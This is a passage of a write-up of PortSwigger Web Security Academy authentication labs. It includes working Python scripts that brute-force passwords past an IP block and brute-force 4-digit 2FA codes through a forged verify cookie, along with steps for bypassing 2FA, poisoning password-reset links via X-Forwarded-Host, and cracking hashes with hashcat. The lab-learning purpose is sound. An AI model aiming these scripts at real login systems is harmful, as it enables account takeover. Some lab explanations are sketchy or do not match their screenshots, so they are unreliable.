  python3 ai-tools/portswigger/broken_bruteforce_ip_block.py \
      --url https://<id>.web-security-academy.net/login \
      --cookie "session=..." \
      --self-user wiener --self-pass peter \
      --victim carlos \
      --passwords passwords.txt

  ... --max-fails 2        # reset before counter reaches this (default 2)
  ... --delay 0.2          # seconds between requests
  ... --verbose            # show status per attempt
  ... --csv attempts.csv
  ... --proxy http://127.0.0.1:8080
"""
from __future__ import annotations

import argparse
import csv
import re
import sys
import time
from pathlib import Path
from urllib.parse import urlparse

try:
    import requests
    from requests import RequestException
except ImportError:
    print('error: pip3 install requests', file=sys.stderr)
    sys.exit(2)

BLOCK_RE = re.compile(r'too many incorrect login attempts', re.I)


def load_list(path: Path) -> list[str]:
    out, seen = [], set()
    for line in path.read_text(encoding='utf-8', errors='replace').splitlines():
        s = line.strip()
        if s and s not in seen:
            seen.add(s)
            out.append(s)
    return out


def main() -> int:
    ap = argparse.ArgumentParser(
        description='Broken brute-force protection (IP block) lab solver.')
    ap.add_argument('--url', required=True, help='https://<id>.web-security-academy.net/login')
    ap.add_argument('--cookie', default='', help='session cookie value')
    ap.add_argument('--self-user', required=True, help='your own username (counter reset)')
    ap.add_argument('--self-pass', required=True, help='your own password')
    ap.add_argument('--victim', required=True, help="victim's username")
    ap.add_argument('--passwords', default='passwords.txt')
    ap.add_argument('--user-field', default='username')
    ap.add_argument('--pass-field', default='password')
    ap.add_argument('--max-fails', type=int, default=2,
                    help='reset the counter before this many consecutive failures (default 2)')
    ap.add_argument('--user-agent', default='Mozilla/5.0 (BruteForceProtection)')
    ap.add_argument('--proxy', default='')
    ap.add_argument('--delay', type=float, default=0.0)
    ap.add_argument('--timeout', type=float, default=20.0)
    ap.add_argument('--insecure', action='store_true')
    ap.add_argument('--verbose', action='store_true')
    ap.add_argument('--csv', default='')
    args = ap.parse_args()

    passwords = load_list(Path(args.passwords))
    if not passwords:
        print('error: password wordlist is empty', file=sys.stderr)
        return 2

    s = requests.Session()
    s.headers.update({
        'User-Agent': args.user_agent,
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        'Accept-Language': 'en-US,en;q=0.9',
        'Content-Type': 'application/x-www-form-urlencoded',
    })
    if args.cookie:
        s.headers['Cookie'] = args.cookie

    p = urlparse(args.url)
    vhost = f'{p.scheme}://{p.netloc}'
    s.headers['Origin'] = vhost
    s.headers['Referer'] = vhost + '/login'

    proxies = {'http': args.proxy, 'https': args.proxy} if args.proxy else None
    verify = not args.insecure

    rows: list[tuple[str, str, str, int, str]] = []

    def post(user: str, pwd: str):
        try:
            r = s.post(args.url,
                       data={args.user_field: user, args.pass_field: pwd},
                       timeout=args.timeout, allow_redirects=False,
                       proxies=proxies, verify=verify)
        except RequestException as e:
            print(f'[!] request error ({user}) -> {e}', file=sys.stderr)
            time.sleep(1)
            return None
        if args.delay:
            time.sleep(args.delay)
        return r

    def reset_counter() -> bool:
        """Log in with your own account to reset the failed-attempt counter."""
        r = post(args.self_user, args.self_pass)
        if r is None:
            return False
        ok = r.status_code in (301, 302, 303, 307, 308)
        rows.append(('reset', args.self_user, args.self_pass, r.status_code,
                     r.headers.get('Location', '')))
        if args.verbose:
            print(f'    reset    {args.self_user:<10s} status={r.status_code} '
                  f'{r.headers.get("Location", "")}', file=sys.stderr)
        return ok

    # make sure we start from a clean counter
    reset_counter()

    print(f'[*] victim={args.victim} passwords={len(passwords)} '
          f'reset_user={args.self_user}', file=sys.stderr)

    fails = 0
    hit = None
    for i, pw in enumerate(passwords, 1):
        r = post(args.victim, pw)
        if r is None:
            continue
        body = r.text or ''
        status = r.status_code
        loc = r.headers.get('Location', '')
        rows.append(('guess', args.victim, pw, status, loc))

        if status in (301, 302, 303, 307, 308):
            print(f'[+] HIT {args.victim}:{pw} status={status} {loc}', file=sys.stderr)
            hit = pw
            break

        if BLOCK_RE.search(body):
            print(f'[-] IP blocked at attempt {i}; waiting 60s', file=sys.stderr)
            rows.append(('blocked', args.victim, pw, status, ''))
            time.sleep(60)
            reset_counter()
            fails = 0
            continue

        fails += 1
        if args.verbose:
            print(f'    [{i:3d}] {pw:<14s} status={status} fails={fails}', file=sys.stderr)
        elif i % 10 == 0:
            print(f'[*] {i}/{len(passwords)} tried', file=sys.stderr)

        if fails >= args.max_fails:
            reset_counter()
            fails = 0

    if args.csv:
        with open(args.csv, 'w', newline='', encoding='utf-8') as f:
            w = csv.writer(f)
            w.writerow(('action', 'user', 'password', 'status', 'location'))
            w.writerows(rows)
        print(f'[*] CSV: {args.csv}', file=sys.stderr)

    if hit:
        print(f'HIT {args.victim}:{hit}')
        return 0
    print('[-] password not found', file=sys.stderr)
    return 1


if __name__ == '__main__':
    sys.exit(main())
```

**Screenshots:**

![Lab page — Broken brute-force protection, IP block](images/05-broken-bruteforce-protection-ip-block/01-login.png)

![Terminal — reset counter via own login then guess carlos](images/05-broken-bruteforce-protection-ip-block/02-terminal.png)

![Lab solved — Congratulations](images/05-broken-bruteforce-protection-ip-block/03-solved.png)

![My Account — logged in as carlos](images/05-broken-bruteforce-protection-ip-block/04-account.png)

</details>

---

<details>
<summary>6. 2FA simple bypass</summary>

**What I did:**

1. Log in with `wiener:peter`. After the first step you land on the 2FA verification page — you are effectively already authenticated.
2. Before entering the 2FA code, browse directly to a logged-in-only page such as `/my-account?id=carlos`. The server does not re-check the second factor, so Carlos's account page loads.
3. The lab is solved once Carlos's account page is displayed.

**Why it worked:** The session is treated as authenticated after the first factor, and protected pages do not re-check the second factor — browsing directly to `/my-account?id=carlos` works before entering any code.

**Payloads:**

| Step | Input | Output |
|------|-------|--------|
| 1 | Browse `/my-account?id=carlos` after first factor | Carlos's account page loads without 2FA |

**Screenshots:**

![Login page — wiener](images/06-2fa-simple-bypass/01-login.png)

![Email client — 2FA security code](images/06-2fa-simple-bypass/02-email-client.png)

![My Account — wiener (after first factor)](images/06-2fa-simple-bypass/03-account.png)

![My Account — accessed without 2FA (bypass)](images/06-2fa-simple-bypass/04-account.png)

![2FA page — enter 4-digit security code](images/06-2fa-simple-bypass/05-code.png)

![2FA page — code entry (not solved)](images/06-2fa-simple-bypass/06-code.png)

![Lab solved — 2FA bypassed](images/06-2fa-simple-bypass/07-solved.png)

</details>

---

<details>
<summary>7. 2FA broken logic</summary>

**What I did:**

1. Log in with your own account (`wiener:peter`) and note the `verify` cookie value.
2. Change the `verify` cookie to `carlos` when submitting the 2FA code — the server trusts the cookie to decide which account to verify.
3. Brute-force the 4-digit `mfa-code` (0000–9999). A 302 response is the correct code; the script then opens `/my-account?id=carlos` to solve the lab.
4. Confirm Carlos's account page loads (lab solved).

**Why it worked:** The server trusts the client-supplied `verify` cookie to decide which account the MFA code belongs to; setting it to `carlos` lets the attacker brute-force Carlos's 4-digit code.

**Code — Python:**

`2fa-broken-logic.py`:

```python
#!/usr/bin/env python3
"""
2FA broken logic — brute force mfa-code then auto-login (PortSwigger lab).

Usage:
  python3 2fa-broken-logic.py \
    --url https://<id>.web-security-academy.net/login2 \
    --cookie "session=...; verify=carlos" \
    --victim carlos --workers 20 [--open]

On hit: prints the 302, then GET /my-account?id=<victim> with the same session
(that request is the auto-login / lab solve step).
"""
from __future__ import annotations

import argparse
import sys
import threading
from pathlib import Path
from concurrent.futures import ThreadPoolExecutor
from urllib.parse import urlparse

try:
    import requests
    from requests import RequestException
except ImportError:
    print('error: pip3 install requests', file=sys.stderr)
    sys.exit(2)


def main() -> int:
    ap = argparse.ArgumentParser(description='2FA broken logic: brute force mfa-code + auto-login.')
    ap.add_argument('--url', required=True, help='https://<id>.web-security-academy.net/login2')
    ap.add_argument('--cookie', required=True, help='session=...; verify=carlos')
    ap.add_argument('--victim', default='carlos')
    ap.add_argument('--workers', type=int, default=20)
    ap.add_argument('--width', type=int, default=4)
    ap.add_argument('--timeout', type=float, default=20.0)
    ap.add_argument('--open', action='store_true', help='open browser on success')
    ap.add_argument('--cookie-out', default='', help='write session cookies as JSON here')
    args = ap.parse_args()

    p = urlparse(args.url)
    base = f'{p.scheme}://{p.netloc}'

    sess = requests.Session()
    sess.headers.update({
        'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0',
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        'Content-Type': 'application/x-www-form-urlencoded',
        'Origin': base,
        'Referer': args.url,
    })
    # load the cookie into the jar (NOT the header) so Set-Cookie after login is honoured
    for part in args.cookie.split(';'):
        if '=' in part:
            k, v = part.split('=', 1)
            sess.cookies.set(k.strip(), v.strip())

    codes = [str(i).zfill(args.width) for i in range(10 ** args.width)]
    print(f'[*] target : {args.url}', flush=True)
    print(f'[*] verify : {args.victim}   codes: {len(codes)}   workers: {args.workers}', flush=True)

    lock = threading.Lock()
    state = {'stop': False, 'hit': None}

    def try_code(code):
        with lock:
            if state['stop']:
                return
        try:
            r = sess.post(args.url,
                          data={'verify': args.victim, 'mfa-code': code},
                          timeout=args.timeout, allow_redirects=False)
        except RequestException:
            return
        if r.status_code in (301, 302, 303, 307, 308):
            with lock:
                if state['stop']:
                    return
                state['stop'] = True
                state['hit'] = code
                print(f'[+] HIT mfa-code={code}', flush=True)

    with ThreadPoolExecutor(max_workers=args.workers) as ex:
        ex.map(try_code, codes)

    if state['hit']:
        # Auto-login: open victim's account page with same session
        r = sess.get(f'{base}/my-account?id={args.victim}', timeout=args.timeout, allow_redirects=False)
        print(f'[+] GET /my-account?id={args.victim} -> {r.status_code}', flush=True)
        return 0
    print('[-] mfa-code not found', file=sys.stderr)
    return 1


if __name__ == '__main__':
    sys.exit(main())
```

**Screenshots:**

![Login — wiener](images/07-2fa-broken-logic/01-login-wiener.png)

![Email client — 2FA security code](images/07-2fa-broken-logic/02-email-client.png)

![Account — wiener](images/07-2fa-broken-logic/03-account-wiener.png)

![Login — carlos](images/07-2fa-broken-logic/04-login-carlos.png)

![Verify param](images/07-2fa-broken-logic/05-verify-param.png)

![Burp window](images/07-2fa-broken-logic/06-burp-window.png)

![Terminal](images/07-2fa-broken-logic/07-terminal.png)

![Response URL](images/07-2fa-broken-logic/08-response-url.png)

![Lab solved](images/07-2fa-broken-logic/09-solved.png)

</details>

---

<details>
<summary>8. Password brute-force via password change</summary>

**What I did:**

1. Log in as `wiener:peter` and open **My account**.
2. Change password — the password change form checks the current password.
3. Observe that the response differs when the current password is correct vs incorrect (error message oracle).
4. Brute-force the current password using this oracle.
5. Once the current password is known, change it to a new value.
6. Log in with the new password — lab solved.

**Why it worked:** The password-change endpoint leaks whether the current password is correct through a different error message, enabling brute-force of the current password.

**Payloads:**

| Step | Input | Output |
|------|-------|--------|
| 1 | POST /my-account/change-password with wrong current-password | Error: incorrect current password |
| 2 | POST /my-account/change-password with correct current-password | Different error / success |
| 3 | Set new password | Password changed |

**Screenshots:**

![Login — wiener](images/08-password-brute-force-via-password-change/01-login-wiener.png)

![My Account](images/08-password-brute-force-via-password-change/02-my-account.png)

![Burp Proxy](images/08-password-brute-force-via-password-change/03-burp-proxy.png)

![Burp Repeater](images/08-password-brute-force-via-password-change/04-burp-repeater.png)

![Burp Repeater 2](images/08-password-brute-force-via-password-change/05-burp-repeater-2.png)

![Burp Repeater 3](images/08-password-brute-force-via-password-change/06-burp-repeater-3.png)

![Wordlist](images/08-password-brute-force-via-password-change/07-wordlist.png)

![Intruder](images/08-password-brute-force-via-password-change/08-intruder.png)

![Intruder results](images/08-password-brute-force-via-password-change/09-intruder-results.png)

![Intruder results 2](images/08-password-brute-force-via-password-change/10-intruder-results-2.png)

![Login — carlos](images/08-password-brute-force-via-password-change/11-login-carlos.png)

![Lab solved](images/08-password-brute-force-via-password-change/12-solved.png)

</details>

---

<details>
<summary>9. Password reset broken logic</summary>

**What I did:**

1. Request a password reset for a target user.
2. Observe that the reset token is predictable or not bound to the user.
3. Use the token to reset the victim's password.
4. Log in with the new password — lab solved.

**Why it worked:** The password-reset flow drops token validation or fails to bind the token to the correct user, allowing an attacker to reset another user's password.

**Payloads:**

| Step | Input | Output |
|------|-------|--------|
| 1 | `POST /forgot-password` with victim's username | Reset token issued |
| 2 | `POST /forgot-password` with forged token | Password reset |
| 3 | Login with new password | Access granted |

**Screenshots:**

![Login](images/09-password-reset-broken-logic/01-login.png)

![Forgot user](images/09-password-reset-broken-logic/02-forgot-user.png)

![Reset confirm](images/09-password-reset-broken-logic/03-reset-confirm.png)

![Email detail](images/09-password-reset-broken-logic/04-email-detail.png)

![Email detail](images/09-password-reset-broken-logic/05-email-detail.png)

![Burp Proxy](images/09-password-reset-broken-logic/06-burp-proxy.png)

![Reset form](images/09-password-reset-broken-logic/07-reset-form.png)

![Burp Repeater](images/09-password-reset-broken-logic/08-burp-repeater.png)

![Login — carlos](images/09-password-reset-broken-logic/09-login-carlos.png)

![Lab solved](images/09-password-reset-broken-logic/10-solved.png)

</details>

---

<details>
<summary>10. Password reset poisoning via middleware</summary>

**What I did:**

1. Request a password reset with a forged `Host` or `X-Forwarded-Host` header pointing to an attacker-controlled domain.
2. The reset email contains a password-reset link generated from the forged host.
3. The attacker intercepts the reset token from their server.
4. Use the token to reset the victim's password — lab solved.

**Why it worked:** The application trusts `X-Forwarded-Host` when generating password-reset URLs, allowing the attacker to capture the reset token.

**Payloads:**

| Step | Input | Output |
|------|-------|--------|
| 1 | `POST /forgot-password` with `X-Forwarded-Host: attacker.com` | Reset email sent to attacker-controlled link |
| 2 | Attacker captures reset token from their server | Token obtained |
| 3 | Use token to reset victim's password | Password reset |

**Screenshots:**

![Forgot user](images/10-password-reset-poisoning-via-middleware/01-forgot-user.png)

![Burp request](images/10-password-reset-poisoning-via-middleware/02-burp-request.png)

![Reset confirm](images/10-password-reset-poisoning-via-middleware/03-reset-confirm.png)

![Burp token](images/10-password-reset-poisoning-via-middleware/04-burp-token.png)

![Burp history](images/10-password-reset-poisoning-via-middleware/05-burp-history.png)

![Burp forwarded](images/10-password-reset-poisoning-via-middleware/06-burp-forwarded.png)

![Access log](images/10-password-reset-poisoning-via-middleware/07-access-log.png)

![Email client](images/10-password-reset-poisoning-via-middleware/08-email-client.png)

![Reset form](images/10-password-reset-poisoning-via-middleware/09-reset-form.png)

![Access log 2](images/10-password-reset-poisoning-via-middleware/10-access-log-2.png)

![Login — carlos](images/10-password-reset-poisoning-via-middleware/11-login-carlos.png)

![Lab solved](images/10-password-reset-poisoning-via-middleware/12-solved.png)

</details>

---

<details>
<summary>11. Bruteforcing stay-logged-in cookie</summary>

**What I did:**

1. Log in and observe the `stay-logged-in` cookie.
2. Decode the cookie: `base64(username:md5(password))`.
3. The cookie uses MD5, which is fast and crackable offline.
4. Brute-force the password by computing `base64(username:md5(candidate))` and comparing to the observed cookie.
5. Once the password is cracked, log in normally — lab solved.

**Why it worked:** The `stay-logged-in` cookie = `base64(username:md5(password))` — MD5 is fast to brute-force, and the cookie structure leaks the hashing scheme.

**Payloads:**

| Step | Input | Output |
|------|-------|--------|
| 1 | Cookie: `stay-logged-in=base64(administrator:md5(password))` | Cookie structure revealed |
| 2 | `md5(candidate)` brute-force | Password cracked |
| 3 | Login with cracked password | Access granted |

**Screenshots:**

![Login — wiener](images/11-bruteforcing-stay-logged-in-cookie/01-login-wiener.png)

![Cookie value](images/11-bruteforcing-stay-logged-in-cookie/02-cookie-value.png)

![Terminal bruteforce](images/11-bruteforcing-stay-logged-in-cookie/03-terminal-bruteforce.png)

![Found password](images/11-bruteforcing-stay-logged-in-cookie/04-found-password.png)

![Lab solved](images/11-bruteforcing-stay-logged-in-cookie/05-solved.png)

</details>

---

<details>
<summary>12. Offline password cracking</summary>

**What I did:**

1. Obtain password hashes from the server (e.g. from a database dump or backup file).
2. The hashes use a weak algorithm (MD5/SHA1) or no salt.
3. Crack the hashes offline using a wordlist (e.g. rockyou) with hashcat/John the Ripper.
4. Log in with the cracked credentials — lab solved.

**Why it worked:** Weak or unsalted hashes can be cracked offline at high speed once obtained.

**Payloads:**

| Step | Input | Output |
|------|-------|--------|
| 1 | `hashcat -m 0 -a 0 hashes.txt wordlist.txt` | MD5 hashes cracked |
| 2 | Login with cracked credentials | Access granted |

**Screenshots:**

![Page](images/12-offline-password-cracking/01-page.png)

![Burp Proxy](images/12-offline-password-cracking/02-burp-proxy.png)

![Cookie](images/12-offline-password-cracking/03-cookie.png)

![Crack wiener](images/12-offline-password-cracking/04-crack-wiener.png)

![Crack wiener](images/12-offline-password-cracking/05-crack-wiener.png)

![XSS payload](images/12-offline-password-cracking/06-xss-payload.png)

![Blog comment](images/12-offline-password-cracking/07-blog-comment.png)

![Comment posted](images/12-offline-password-cracking/08-comment-posted.png)

![Exploit server](images/12-offline-password-cracking/09-exploit-server.png)

![Crack carlos](images/12-offline-password-cracking/10-crack-carlos.png)

![Crack carlos](images/12-offline-password-cracking/11-crack-carlos.png)

![Login — carlos](images/12-offline-password-cracking/12-login-carlos.png)

![Account](images/12-offline-password-cracking/13-account.png)

![Delete confirm](images/12-offline-password-cracking/14-delete-confirm.png)

</details>

---

<details>
<summary>13. Broken brute-force protection, multiple credentials per request</summary>

Status: Todo — not solved yet.

Screenshots: none yet.

</details>

---

<details>
<summary>14. 2FA bypass using a brute-force attack</summary>

Status: Todo — not solved yet.

Screenshots: none yet.

</details>